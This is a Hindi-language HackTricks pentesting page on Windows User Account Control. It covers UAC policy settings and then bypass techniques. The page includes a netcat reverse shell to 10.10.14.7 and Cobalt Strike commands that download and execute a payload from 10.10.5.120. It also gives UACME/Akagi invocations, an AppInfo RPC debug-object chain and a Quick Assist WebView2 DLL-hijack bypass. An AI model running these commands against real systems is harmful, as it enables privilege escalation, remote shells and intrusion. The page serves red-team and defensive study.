# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - उपयोगकर्ता खाता नियंत्रण

{{#include ../../banners/hacktricks-training.md}}

## UAC

[उपयोगकर्ता खाता नियंत्रण (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) एक ऐसी सुविधा है जो **उच्च विशेषाधिकार वाले कार्यों के लिए सहमति का संकेत** सक्षम करती है। एप्लिकेशन के `integrity` स्तर अलग-अलग होते हैं, और **उच्च स्तर** वाला प्रोग्राम ऐसे कार्य कर सकता है जो **संभावित रूप से सिस्टम को नुकसान पहुँचा सकते हैं**। UAC सक्षम होने पर, एप्लिकेशन और कार्य हमेशा **गैर-व्यवस्थापक खाते के सुरक्षा संदर्भ में चलते हैं** , जब तक कि कोई व्यवस्थापक स्पष्ट रूप से इन एप्लिकेशन/कार्यों को सिस्टम पर चलने के लिए व्यवस्थापक-स्तर की पहुँच की अनुमति न दे। यह एक सुविधाजनक सुविधा है, जो व्यवस्थापकों को अनजाने में किए गए बदलावों से बचाती है, लेकिन इसे सुरक्षा सीमा नहीं माना जाता।<sup>[[2]](#references)</sup>

अखंडता स्तरों के बारे में अधिक जानकारी के लिए:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

UAC लागू होने पर, व्यवस्थापक उपयोगकर्ता को 2 टोकन दिए जाते हैं: नियमित कार्रवाइयाँ मध्यम अखंडता स्तर पर करने के लिए एक मानक उपयोगकर्ता टोकन, और व्यवस्थापक विशेषाधिकारों वाला एक टोकन।

इस [पृष्ठ](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) में UAC के काम करने के तरीके पर विस्तार से चर्चा की गई है और इसमें लॉगऑन प्रक्रिया, उपयोगकर्ता अनुभव, और UAC आर्किटेक्चर शामिल हैं।<sup>[[2]](#references)</sup> व्यवस्थापक सुरक्षा नीतियों का उपयोग करके यह कॉन्फ़िगर कर सकते हैं कि UAC उनके संगठन के लिए स्थानीय स्तर पर (secpol.msc का उपयोग करके) कैसे काम करे, या Active Directory डोमेन परिवेश में Group Policy Objects (GPO) के ज़रिए इसे कॉन्फ़िगर करके लागू कर सकते हैं। विभिन्न सेटिंग पर [यहाँ](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings) विस्तार से चर्चा की गई है। UAC के लिए Group Policy की 10 सेटिंग निर्धारित की जा सकती हैं। निम्न तालिका में अतिरिक्त विवरण दिए गए हैं:

| Group Policy सेटिंग                                                                                                                                                                                                                                                                                                                                                           | रजिस्ट्री कुंजी                | डिफ़ॉल्ट सेटिंग                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [उपयोगकर्ता खाता नियंत्रण: अंतर्निहित व्यवस्थापक खाते के लिए व्यवस्थापक अनुमोदन मोड](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (अक्षम)                                             |
| [उपयोगकर्ता खाता नियंत्रण: व्यवस्थापक अनुमोदन मोड में व्यवस्थापकों के लिए उन्नयन संकेत का व्यवहार](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (सुरक्षित डेस्कटॉप पर गैर-Windows बाइनरी के लिए सहमति का संकेत दें) |
| [उपयोगकर्ता खाता नियंत्रण: मानक उपयोगकर्ताओं के लिए उन्नयन संकेत का व्यवहार](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (सुरक्षित डेस्कटॉप पर क्रेडेंशियल के लिए संकेत दें)         |
| [उपयोगकर्ता खाता नियंत्रण: एप्लिकेशन इंस्टॉलेशन का पता लगाएँ और उन्नयन के लिए संकेत दें](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (सक्षम; Enterprise में डिफ़ॉल्ट रूप से अक्षम)           |
| [उपयोगकर्ता खाता नियंत्रण: केवल हस्ताक्षरित और सत्यापित निष्पादन योग्य फ़ाइलों को उन्नत करें](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (अक्षम)                                             |
| [उपयोगकर्ता खाता नियंत्रण: केवल सुरक्षित स्थानों पर इंस्टॉल किए गए UIAccess अनुप्रयोगों को उन्नत करें](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (सक्षम)                                              |
| [उपयोगकर्ता खाता नियंत्रण: सभी व्यवस्थापकों को व्यवस्थापक अनुमोदन मोड में चलाएँ](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (सक्षम)                                              |
| [उपयोगकर्ता खाता नियंत्रण: UIAccess अनुप्रयोगों को सुरक्षित डेस्कटॉप का उपयोग किए बिना उन्नयन के लिए संकेत देने की अनुमति दें](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (अक्षम)                                             |
| [उपयोगकर्ता खाता नियंत्रण: उन्नयन के लिए संकेत देते समय सुरक्षित डेस्कटॉप पर स्विच करें](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (सक्षम)                                              |
| [उपयोगकर्ता खाता नियंत्रण: फ़ाइल और रजिस्ट्री में लिखने की विफलताओं को प्रति-उपयोगकर्ता स्थानों पर वर्चुअलाइज़ करें](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (सक्षम)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Windows पर सॉफ़्टवेयर इंस्टॉल करने की नीतियाँ

**स्थानीय सुरक्षा नीतियाँ** (अधिकांश सिस्टम पर "secpol.msc") डिफ़ॉल्ट रूप से **गैर-व्यवस्थापक उपयोगकर्ताओं को सॉफ़्टवेयर इंस्टॉल करने से रोकने** के लिए कॉन्फ़िगर की गई होती हैं। इसका अर्थ है कि भले ही कोई गैर-व्यवस्थापक उपयोगकर्ता आपके सॉफ़्टवेयर का इंस्टॉलर डाउनलोड कर सके, फिर भी वह व्यवस्थापक खाते के बिना उसे चला नहीं पाएगा।

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>UAC को उन्नयन के लिए पूछने हेतु बाध्य करने वाली रजिस्ट्री कुंजियाँ

व्यवस्थापक अधिकारों के बिना एक मानक उपयोगकर्ता के रूप में, आप यह सुनिश्चित कर सकते हैं कि जब "मानक" खाता कुछ विशेष क्रियाएँ करने का प्रयास करे, तो UAC उससे **क्रेडेंशियल मांगे**। इसके लिए कुछ **रजिस्ट्री कुंजियों** में बदलाव करना आवश्यक होगा, जिसके लिए आपको व्यवस्थापक अनुमतियों की आवश्यकता है—जब तक कि कोई **UAC बायपास** न हो, या हमलावर पहले से ही व्यवस्थापक के रूप में लॉग इन न हो।

भले ही उपयोगकर्ता **व्यवस्थापक** समूह में हो, ये बदलाव उसे प्रशासनिक कार्रवाइयाँ करने के लिए **अपने खाते के क्रेडेंशियल फिर से दर्ज करने** के लिए बाध्य करते हैं।

**व्यवहार में, यह तभी उपयोगी है जब आपके पास पहले से ही एक उन्नत टोकन, UAC बायपास, या ऐसी गलत कॉन्फ़िगरेशन हो जो आपको इन कुंजियों को बदलने देती हो; अन्यथा रजिस्ट्री में लिखना स्वयं अवरुद्ध हो जाता है।**

जिन रजिस्ट्री कुंजियों और प्रविष्टियों को आपको बदलना होगा, वे निम्नलिखित हैं (कोष्ठकों में उनके डिफ़ॉल्ट मान दिए गए हैं):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

यह काम स्थानीय सुरक्षा नीति टूल के माध्यम से मैन्युअल रूप से भी किया जा सकता है। बदलाव करने के बाद, प्रशासनिक कार्रवाइयों के लिए उपयोगकर्ता को अपने क्रेडेंशियल फिर से दर्ज करने होंगे।

### <span class="translation-source-anchor" id="note"></span>ध्यान दें

**उपयोगकर्ता खाता नियंत्रण कोई सुरक्षा सीमा नहीं है।** इसलिए, स्थानीय विशेषाधिकार-वृद्धि के किसी एक्सप्लॉइट के बिना मानक उपयोगकर्ता अपने खातों से बाहर निकलकर व्यवस्थापक अधिकार प्राप्त नहीं कर सकते।

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>किसी उपयोगकर्ता से 'कंप्यूटर तक पूर्ण पहुँच' माँगें

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>UAC विशेषाधिकार

- Internet Explorer का संरक्षित मोड, उच्च अखंडता स्तर वाली प्रक्रियाओं (जैसे वेब ब्राउज़र) को निम्न अखंडता स्तर के डेटा (जैसे अस्थायी Internet फ़ाइलों का फ़ोल्डर) तक पहुँचने से रोकने के लिए अखंडता जाँचों का उपयोग करता है। यह ब्राउज़र को निम्न-अखंडता टोकन के साथ चलाकर किया जाता है। जब ब्राउज़र निम्न-अखंडता क्षेत्र में संग्रहीत डेटा तक पहुँचने का प्रयास करता है, तो ऑपरेटिंग सिस्टम प्रक्रिया के अखंडता स्तर की जाँच करता है और उसी के अनुसार पहुँच की अनुमति देता है। यह सुविधा रिमोट कोड निष्पादन हमलों को सिस्टम पर संवेदनशील डेटा तक पहुँचने से रोकने में मदद करती है।
- जब कोई उपयोगकर्ता Windows में लॉग ऑन करता है, तो सिस्टम एक एक्सेस टोकन बनाता है जिसमें उपयोगकर्ता के विशेषाधिकारों की सूची होती है। विशेषाधिकारों को उपयोगकर्ता के अधिकारों और क्षमताओं के संयोजन के रूप में परिभाषित किया जाता है। टोकन में उपयोगकर्ता के क्रेडेंशियल की सूची भी होती है। ये वे क्रेडेंशियल हैं जिनका उपयोग कंप्यूटर और नेटवर्क पर मौजूद संसाधनों के लिए उपयोगकर्ता को प्रमाणित करने हेतु किया जाता है।

### <span class="translation-source-anchor" id="autoadminlogon"></span>स्वचालित व्यवस्थापक लॉगऑन

स्टार्टअप पर किसी विशिष्ट उपयोगकर्ता को Windows में स्वचालित रूप से लॉग ऑन कराने के लिए, **`AutoAdminLogon` रजिस्ट्री कुंजी** सेट करें। यह कियोस्क परिवेशों या परीक्षण के लिए उपयोगी है। इसका उपयोग केवल सुरक्षित सिस्टम पर करें, क्योंकि इससे पासवर्ड रजिस्ट्री में उजागर हो जाता है।

रजिस्ट्री संपादक या `reg add` का उपयोग करके निम्न कुंजियाँ सेट करें:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = उपयोगकर्ता नाम
  - `DefaultPassword` = पासवर्ड

सामान्य लॉगऑन व्यवहार पर लौटने के लिए, `AutoAdminLogon` को 0 पर सेट करें।

## <span class="translation-source-anchor" id="uac-bypass"></span>UAC बायपास

> [!TIP]
> ध्यान दें कि यदि आपके पास पीड़ित के सिस्टम तक ग्राफ़िकल पहुँच है, तो UAC बायपास करना आसान है, क्योंकि UAC प्रॉम्प्ट आने पर आप बस "हाँ" पर क्लिक कर सकते हैं

UAC बायपास की ज़रूरत निम्न स्थिति में होती है: **UAC सक्रिय हो, आपकी प्रक्रिया मध्यम अखंडता वाले संदर्भ में चल रही हो, और आपका उपयोगकर्ता व्यवस्थापक समूह का सदस्य हो**।

यह बताना ज़रूरी है कि **यदि UAC का सुरक्षा स्तर सर्वोच्च (हमेशा) पर सेट है, तो उसे बायपास करना अन्य किसी भी स्तर (डिफ़ॉल्ट) की तुलना में बहुत कठिन होता है।**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>मध्यम-अखंडता वाले शेल से त्वरित प्रारंभिक जाँच

बायपास आज़माने से पहले, पुष्टि करें कि आप सही परिस्थिति में हैं और होस्ट के बिल्ड का मिलान ज्ञात रूप से काम करने वाले तरीकों से करें:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

व्यावहारिक सुझाव:
- यदि `EnableLUA=0` है, तो आपको बायपास की ज़रूरत नहीं है: कोई भी व्यवस्थापक टोकन सीधे उच्च अखंडता का अनुरोध कर सकता है।
- `ConsentPromptBehaviorAdmin=2` या `5` ऑटो-एलिवेट / COM-आधारित बायपास के लिए आम परिस्थिति है।
- `Always Notify` सुरक्षा का स्तर बढ़ाता है, लेकिन फिर भी विफलता मान लेने के बजाय सटीक बिल्ड का परीक्षण करें: UACME अब भी आधुनिक Windows बिल्ड पर `AlwaysNotify compatible` कुछ तरीकों को ट्रैक करता है।<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC अक्षम

यदि UAC पहले से अक्षम है (`ConsentPromptBehaviorAdmin` का मान **`0`** है), तो आप इस तरह की किसी चीज़ का उपयोग करके **एडमिन विशेषाधिकारों के साथ रिवर्स शेल चला सकते हैं** (उच्च इंटेग्रिटी स्तर):

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>टोकन डुप्लिकेशन से UAC बायपास

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>लोकल RPC + दोबारा इस्तेमाल किया जा सकने वाला डिबग ऑब्जेक्ट

AppInfo लोकल RPC इंटरफ़ेस `201ef99a-7fa0-444c-9399-19ba84f12a1a` डिबगिंग सक्षम करके एक प्रक्रिया बना सकता है। एक ही थ्रेड पर डिबगिंग के साथ बनाई गई प्रक्रियाएँ उस थ्रेड का डिबग ऑब्जेक्ट साझा करती हैं; प्रक्रिया-निर्माण का डिबग इवेंट पूर्ण-अभिगम वाला प्रक्रिया हैंडल देता है, भले ही RPC परिणाम स्वयं केवल सीमित अभिगम देता हो। इससे डिबग ऑब्जेक्ट का दोबारा उपयोग, Administrators समूह के मध्यम-इंटेग्रिटी सदस्य के लिए UAC प्रिमिटिव बन जाता है।<sup>[[11]](#references)[[12]](#references)</sup>

एक व्यावहारिक श्रृंखला यह है:<sup>[[11]](#references)[[12]](#references)</sup>

1. डिबगिंग सक्षम करके एक गैर-एलिवेटेड बलि-प्रक्रिया बनाने के लिए लोकल RPC मेथड को (सीधे या `NdrAsyncClientCall` के माध्यम से) कॉल करें।
2. `ProcessDebugObjectHandle` को `NtQueryInformationProcess` से क्वेरी करें, उसे `NtRemoveProcessDebug` से अलग करें, ऑब्जेक्ट को अपने पास रखें और बलि-प्रक्रिया को समाप्त करें।
3. एक विश्वसनीय ऑटो-एलिवेटेड प्रक्रिया बनाने के लिए उसी RPC इंटरफ़ेस का उपयोग करें, फिर `DbgUiSetThreadDebugObject` के माध्यम से सहेजे गए ऑब्जेक्ट को कॉलिंग थ्रेड से जोड़ें।
4. `WaitForDebugEvent` कॉल करें और `CREATE_PROCESS_DEBUG_EVENT` प्रक्रिया हैंडल लें; जारी रखने से पहले उसे `NtDuplicateObject` से डुप्लिकेट करें।
5. डुप्लिकेट किए गए हैंडल को `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` दें और एक विस्तारित स्टार्टअप-जानकारी संरचना के साथ पेलोड लॉन्च करें। इससे एलिवेटेड प्रक्रिया संदर्भ का दोबारा उपयोग होता है और चाइल्ड को ऐसा पैरेंट संबंध भी मिलता है जो विश्वसनीय दिखता है।

केवल ऑटो-एलिवेटेड बाइनरी पर नहीं, बल्कि इस छोटे क्रम पर नज़र रखें: लोकल AppInfo RPC प्रक्रिया निर्माण, `ProcessDebugObjectHandle` क्वेरी, डिबगर को अलग करना/फिर जोड़ना, तुरंत होने वाला प्रक्रिया-निर्माण डिबग इवेंट, हैंडल डुप्लिकेशन, और ऐसी चाइल्ड प्रक्रिया जिसका दर्ज पैरेंट, निर्माण API चलाने वाली प्रक्रिया से मेल न खाता हो।<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**बहुत** बुनियादी UAC "बायपास" (फ़ाइल सिस्टम तक पूर्ण पहुँच)

यदि आपके पास Administrators समूह के किसी उपयोगकर्ता का शेल है, तो आप SMB (फ़ाइल सिस्टम) के माध्यम से **C$ साझा फ़ोल्डर को माउंट** करके स्थानीय रूप से एक नई डिस्क में जोड़ सकते हैं और आपको **फ़ाइल सिस्टम की हर चीज़ तक पहुँच** मिल जाएगी (Administrator के होम फ़ोल्डर तक भी)।

> [!WARNING]
> **लगता है कि अब यह तरकीब काम नहीं कर रही**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Cobalt Strike के साथ UAC बायपास

Cobalt Strike की तकनीकें तभी काम करेंगी जब UAC अपनी अधिकतम सुरक्षा सेटिंग पर न हो

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** और **Metasploit** में भी **UAC** को **बायपास** करने के कई मॉड्यूल हैं।

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>एलिवेटेड COM इंटरफ़ेस (`ICMLuaUtil` / `CMSTPLUA`)

आधुनिक बिल्ड में ऑटो-एलिवेटेड COM ऑब्जेक्ट अब भी UAC के लिए एक व्यावहारिक हमला-सतह हैं। UACME अब भी `ICMLuaUtil` को मौजूदा Windows शाखाओं पर काम करते हुए दर्ज करता है, और आक्रामक टूलिंग `CMSTPLUA` को अनुकूलित करती रहती है—इसके लिए इंटरैक्टिव डेस्कटॉप प्रक्रिया, 64-बिट निष्पादन, और कभी-कभी COM Elevation Moniker को कॉल करने से पहले PEB/प्रक्रिया का छद्मरूपण इस्तेमाल किया जाता है।<sup>[[3]](#references)</sup>

व्यावहारिक सुझाव:
- उपयोगकर्ता के **इंटरैक्टिव सत्र** में **64-बिट** प्रक्रिया को प्राथमिकता दें (आमतौर पर `explorer.exe` या उसकी कोई चाइल्ड प्रक्रिया)।
- यदि रॉ शेल विफल हो जाए, तो भोले-भाले `CreateProcess` रैपर के बजाय BOF / UACME कार्यान्वयन से दोबारा प्रयास करें।
- अपेक्षा रखें कि चाइल्ड निष्पादन **अलग उन्नत प्रक्रिया** में होगा; कई BOF मौजूदा beacon को उसी प्रक्रिया में उन्नत नहीं करते।

### <span class="translation-source-anchor" id="krbuacbypass"></span>KRBUAC बायपास

दस्तावेज़ीकरण और टूल [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass) में

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>UAC बाइपास एक्सप्लॉइट

[**UACME**](https://github.com/hfiref0x/UACME) UAC बाइपास तकनीकों का संग्रह है। इसे Visual Studio या MSBuild से कंपाइल करें; बिल्ड कई एक्ज़ीक्यूटेबल बनाता है (उदाहरण के लिए, `Source\Akagi\output\x64\Debug\Akagi.exe`), इसलिए लक्ष्य बिल्ड के लिए उपयुक्त तरीका चुनें।<sup>[[3]](#references)</sup>\
सावधान रहें: कुछ बाइपास ऐसे प्रोग्राम या प्रॉम्प्ट शुरू करते हैं जो दिखाई देते हैं और उपयोगकर्ता को सचेत कर सकते हैं।<sup>[[3]](#references)</sup>

UACME में **वह बिल्ड संस्करण दिया गया है जिससे हर तकनीक काम करने लगी**।<sup>[[3]](#references)</sup> आप अपने संस्करणों को प्रभावित करने वाली तकनीक खोज सकते हैं:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

साथ ही, [इस](https://en.wikipedia.org/wiki/Windows_10_version_history) पेज का उपयोग करके आप बिल्ड संस्करणों से Windows रिलीज़ `1607` प्राप्त कर सकते हैं।

एक व्यावहारिक कार्यप्रवाह यह है कि पहले **होस्ट बिल्ड का आकलन करें**, और उसके बाद ही उससे मेल खाने वाला तरीका आज़माएँ:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` स्थानीय बिल्ड की उसके ज्ञात UAC तरीकों से तुरंत तुलना करता है, जो बेकार PoC को तेज़ी से हटाने में उपयोगी है।<sup>[[4]](#references)</sup>
- सटीक बिल्ड के लिए बाइपास का मिलान करने हेतु `UACME` अब भी सबसे अच्छी सार्वजनिक सूची है। संस्करण 3.7.1 में तरीके 83–85 जोड़े गए, जबकि उससे पहले की रिलीज़ में मौजूदा तरीकों को **Windows 11 25H2** पर फिर से परखा गया था; यह मानने के बजाय कि पुराना PoC अब भी बिना बदलाव के काम करेगा, तरीकों की तालिका और रिलीज़ नोट फिर से जाँचें।<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Always Notify के साथ संगत WNF/UIAccess चेन (UACME 3.7.1)

`Always Notify` हर UAC बाइपास को समाप्त नहीं करता। UACME 3.7.1 में तीन नए x64 तरीके लागू किए गए हैं, जो उपयोगकर्ता-नियंत्रित environment/protocol स्थिति को उन्नत scheduled-task या UIAccess व्यवहार के साथ जोड़ते हैं, और इन सभी को `AlwaysNotify compatible` चिह्नित किया गया है:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** WNF-ट्रिगर किए गए `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` को उन्नत `taskhostw.exe` से `unifiedconsent.dll` साइड-लोड करवाने के लिए `SystemRoot` को रीडायरेक्ट करें। UACME इसे Windows 10 बिल्ड 19041 से ट्रैक करता है।
- **84 — TabTip:** UIAccess `TabTip.exe` पर इसी environment-variable प्रिमिटिव का उपयोग करें, जो बिल्ड के अनुसार `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` या `rsaenh.dll` लोड करता है; फिर इससे बने high-integrity UIAccess संदर्भ से आगे बढ़ें। UACME इसे Windows 8.1 / Server 2016 से ट्रैक करता है।
- **85 — Narrator:** प्रति-उपयोगकर्ता `feedback-hub` प्रोटोकॉल को हाईजैक करें, `Alt+CapsLock+F` से Narrator चलाएँ, फिर `OskSupport.dll` को साइड-लोड करने वाली `osk.exe` की लिखने योग्य कॉपी लॉन्च करें। इसके लिए इंटरैक्टिव डेस्कटॉप आवश्यक है और इसे Windows 10 1809 / Server 2019 से ट्रैक किया गया है।

UACME के दस्तावेज़ों के अनुसार payload units और Akagi बनाने के बाद, मेल खाने वाला तरीका नंबर चलाएँ (वैकल्पिक कमांड का डिफ़ॉल्ट `cmd.exe` है):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

तरीके 84 और 85 UIAccess/डेस्कटॉप इंटरैक्शन पर निर्भर करते हैं, इसलिए Session 0 या गैर-इंटरैक्टिव सेवा शेल से इनके बिना बदलाव के काम करने की अपेक्षा न करें। तीनों environment/protocol स्थिति में बदलाव करते हैं और DLL स्टेज करते हैं; कार्यान्वयन की जाँच करें और परीक्षण के बाद उन अवशेषों को हटा दें।<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Quick Assist WebView2 लोडर ओवरराइड (हमेशा सूचित करें)

क्लासिक UAC पर, हस्ताक्षरित UIAccess `QuickAssist.exe` **हमेशा सूचित करें** सेटिंग पर भी सहमति के प्रॉम्प्ट के बिना शुरू हो सकता है। इसका WebView2 लोडर प्रति-उपयोगकर्ता `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` ओवरराइड स्वीकार करता है, जिसमें `QuickAssist.exe` स्ट्रिंग मान चुने गए फ़ोल्डर की ओर संकेत करता है। यदि उस फ़ोल्डर में `EBWebView\x64\EmbeddedBrowserWebView.dll` पर हमलावर की DLL मौजूद है (या 32-बिट बिल्ड के लिए `x86` पर), तो DLL हाई-इंटिग्रिटी UIAccess प्रक्रिया के भीतर लोड होती है। यह **अभी तक एडमिनिस्ट्रेटर टोकन नहीं है**: एडमिन विशेषाधिकार पाने के लिए, उसी डेस्कटॉप पर विंडो वाली किसी मौजूदा हाई-इंटिग्रिटी प्रक्रिया में जाएँ, या ऐसी सुलभ एलिवेटेड टास्क शुरू करें जो ऐसी प्रक्रिया बनाए, [UIAccess विंडो-हुक/प्रोसेस-हैंडल वर्कफ़्लो](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape) का उपयोग करके।<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

मूल PoC WebView2 DLL और संस्करण संसाधन को पैकेज करता है, अस्थायी ओवरराइड लिखता है, `ms-quick-assist:` लॉन्च करता है और बाद में अपने आर्टिफ़ैक्ट हटा देता है। PoC और उसकी नमूना DLL बनाएँ, फिर Quick Assist और WebView2 इंस्टॉल किए गए इंटरैक्टिव क्लाइंट सत्र से परीक्षण करें; UACME में विधि **81** एक अन्य कार्यान्वयन है। मौजूदा **Administrator Protection** बिल्ड पर यह काम करेगा, ऐसा न मानें: Microsoft ने UIAccess लॉन्च को फ़िल्टर किए गए शैडो-एडमिन टोकन का उपयोग करने के लिए बदल दिया है, जिससे इस लोडर ओवरराइड के लिए साझा उपयोगकर्ता-प्रोफ़ाइल की पूर्वशर्त हट जाती है।<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>UAC बायपास – fodhelper.exe (रजिस्ट्री हाइजैक)

